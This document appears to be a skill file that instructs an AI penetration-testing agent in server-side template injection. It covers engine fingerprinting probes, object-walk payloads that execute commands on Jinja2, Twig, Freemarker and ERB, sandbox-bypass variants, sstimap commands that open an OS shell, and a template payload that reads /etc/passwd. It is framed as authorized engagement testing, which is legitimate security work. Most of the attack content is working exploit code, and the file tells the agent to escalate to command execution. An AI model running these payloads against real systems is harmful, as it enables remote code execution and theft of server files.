---
name: ssti
description: "Invoke skill when the engagement authorizes server-side template injection testing: template engine fingerprinting, arithmetic and object-walk probes, sandbox escape per engine, and escalation from expression evaluation to file read and command execution."
---

# Server-Side Template Injection

Companion to `api-security`. Standing finding quality gates apply — `{{7*7}}` returning 49 is a confirmed injection; a finding needs the engine named and the impact reached.

## Boundaries

- Arithmetic first, object walk second, RCE last. Do not open with a shell payload.
- Sandbox escapes are engine- and version-specific. Fingerprint before you pick one; a Jinja payload against Twig wastes the budget.
- `sstimap` automates the mechanical part, but its engine guess is a guess — verify the arithmetic result yourself before trusting its RCE path.

## Phase 1: find the sink

Anything rendered server-side from user input:

- `name=`, `title=`, `subject=`, `message=`, `template=`, `content=`, `body=`
- Email/notification templates, invoice and PDF generators, report exports
- Error pages that echo the input through a template
- CMS theme/block preview, "custom template" features, mail-merge fields
- Filename fields where the name is rendered into a generated document

## Phase 2: fingerprint the engine

Send a polyglot arithmetic probe and read which one evaluates:

```
${7*7}      {{7*7}}      #{7*7}      {7*7}      <%= 7*7 %>      @(7*7)
```

| Result | Engine |
|---|---|
| `49` from `{{7*7}}` | Jinja2, Twig, Nunjucks, Django (all — narrow next) |
| `{{7*'7'}}` → `7777777` | Jinja2 |
| `{{7*'7'}}` → `49` | Twig |
| `49` from `${7*7}` | Freemarker, JSP EL, Thymeleaf |
| `49` from `#{7*7}` | Ruby (ERB/Slim), Thymeleaf |
| `49` from `<%= 7*7 %>` | ERB, EJS |
| `49` from `@(7*7)` | Razor |

Then confirm with an engine-specific object probe: Jinja `{{config}}`, Twig `{{_self}}`, Freemarker `${.version}`, ERB `<%= self.class %>`.

## Phase 3: walk to the object graph

Jinja2 (Python):

```
{{ ''.__class__.__mro__[1].__subclasses__() }}
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

Twig (PHP):

```
{{ _self.env.registerUndefinedFilterCallback("exec") }}{{ _self.env.getFilter("id") }}
{{ ['id']|filter('system') }}
```

Freemarker (Java):

```
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
```

ERB (Ruby):

```
<%= system('id') %>
<%= `id` %>
```

## Phase 4: bypass the sandbox

- Blocked `_`, `[]`, `.`: use `|attr('__class__')`, `request|attr('application')`, `{{''['__class__']}}`
- Blocked quotes: `{{dict(__class__=1)}}`, `{{lipsum.__globals__}}`
- Blocked `{{ }}`: try `{% %}` statement form, or `${}` if the engine also accepts it
- Jinja sandbox (`SandboxedEnvironment`): `{{lipsum.__globals__['os'].popen('id').read()}}` still works; if `os` is stripped, walk `__builtins__`
- Twig sandbox: `{{['id']|filter('system')}}` needs the `filter` tag; otherwise `{{_self.env.registerUndefinedFilterCallback('system')}}`

## Phase 5: automate and extract

```bash
# engine detection + level escalation
sstimap -u "https://host/render?name=test"

# direct payload, POST body
sstimap -u "https://host/render" -d "name=test" -e jinja

# file read once RCE is confirmed
sstimap -u "https://host/render?name=test" --os-shell
```

Manual file read when the shell is blocked: `{{lipsum.__globals__['os'].popen('cat /etc/passwd').read()}}`.

## Completion self-check

- [ ] Engine named from a real fingerprint, not assumed
- [ ] Arithmetic proof recorded (the literal `49` in the response)
- [ ] Object walk shown step by step to the executing call
- [ ] Impact measured: command output or file content actually returned
- [ ] The sandbox/filter that was bypassed is named

## Worker checklist

- [ ] Arithmetic probe before any object payload
- [ ] Engine confirmed with a second, engine-specific probe
- [ ] `sstimap` output saved to a file and grepped, not pasted whole
- [ ] Command output captured verbatim in the evidence
- [ ] One fact per sink with the working payload
- [ ] `report_finding` only after output came back

## Penetration testing checklist

- [ ] Every template-rendering input enumerated, including PDF/email/export paths
- [ ] All six polyglot probes sent before calling a sink clean
- [ ] Engine fingerprinted and version read where exposed
- [ ] Object walk completed to an executing primitive
- [ ] Sandbox bypass attempted where a sandbox is present
- [ ] Impact escalated to file read and command execution
- [ ] Evidence carries the payload, the arithmetic proof, and the command output
